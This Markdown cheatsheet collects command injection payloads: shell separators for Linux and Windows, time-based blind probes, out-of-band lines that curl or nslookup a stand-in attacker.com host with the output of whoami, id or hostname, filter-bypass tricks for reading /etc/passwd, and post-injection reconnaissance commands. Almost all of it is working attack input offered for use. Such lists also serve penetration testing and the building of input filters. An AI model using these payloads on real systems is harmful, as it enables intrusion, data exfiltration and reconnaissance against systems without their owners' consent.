# Command Injection Payload Cheatsheet

## Basic Separators (Linux)
```
; whoami
& whoami
| whoami
|| whoami
&& whoami
`whoami`
$(whoami)
%0a whoami
```

## Basic Separators (Windows)
```
& whoami
| whoami
|| whoami
&& whoami
%0a whoami
```

## Time-Based Blind Detection
```bash
# Linux
; sleep 5
| sleep 5
& sleep 5
$(sleep 5)
`sleep 5`
; ping -c 5 127.0.0.1

# Windows
& ping -n 5 127.0.0.1
; timeout /t 5
| timeout /t 5
```

## OOB Blind Confirmation
```bash
# Replace attacker.com with your interactsh / Burp Collaborator URL
; curl http://attacker.com/$(whoami)
; nslookup $(hostname).attacker.com
; wget -q http://attacker.com/rce-test
`curl http://attacker.com/confirm`
$(curl http://attacker.com/$(id|base64))
```

## Filter Bypass — No Spaces
```bash
{cat,/etc/passwd}
cat</etc/passwd
cat%09/etc/passwd
IFS=,;cat,/etc/passwd
```

## Filter Bypass — Keyword Obfuscation
```bash
c\at /etc/passwd
ca''t /etc/passwd
w'h'o'a'm'i
/usr/bin/c?t /etc/passwd
$(printf '\x63\x61\x74') /etc/passwd
```

## Filter Bypass — No Slash
```bash
# Extract / from $HOME or $PATH
echo ${HOME:0:1}          # outputs /
cat${HOME:0:1}etc${HOME:0:1}passwd

# Use $'\57' (octal for /)
cat $'\57'etc$'\57'passwd
```

## Quick Info Gathering After Injection
```bash
; id; hostname; uname -a; ifconfig; cat /etc/passwd
; whoami /priv && net user && ipconfig /all   # Windows
```
